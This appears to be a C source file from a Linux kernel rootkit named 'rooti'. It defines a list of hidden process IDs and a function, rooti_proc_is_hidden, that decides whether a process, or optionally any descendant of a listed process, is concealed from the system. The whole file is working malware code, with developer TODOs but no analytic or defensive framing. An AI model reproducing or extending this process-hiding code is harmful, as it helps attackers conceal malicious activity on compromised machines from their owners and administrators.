#include <linux/types.h>
#include <linux/list.h>
#include <linux/rcupdate.h>
#include <linux/sched.h>
#include "../../utils.h"
#include "../../state.h"
#include "../../config.h"
#include "proc.h"

LIST_HEAD(rooti_hidden_pids);

// TODO: look into potential namespace issue
// TODO: look into potential pid/tgid issue
bool rooti_proc_is_hidden(pid_t pid)
{
#ifndef ROOTI_HIDE_CHILD_PROCS
    return rooti_pid_present(&rooti_hidden_pids, pid);
#else
    struct task_struct *task;
    bool found = false;

    rcu_read_lock();

    task = pid_task(find_vpid(pid), PIDTYPE_PID);
    if (task == NULL) {
        ROOTI_DEBUG("pid_task() failed");
        goto out;
    }

    while (task != &init_task) {
        if (rooti_pid_present(&rooti_hidden_pids, task->pid)) {
            found = true;
            break;
        }

        task = rcu_dereference(task->real_parent);
    }

out:
    rcu_read_unlock();
    return found;
#endif
}
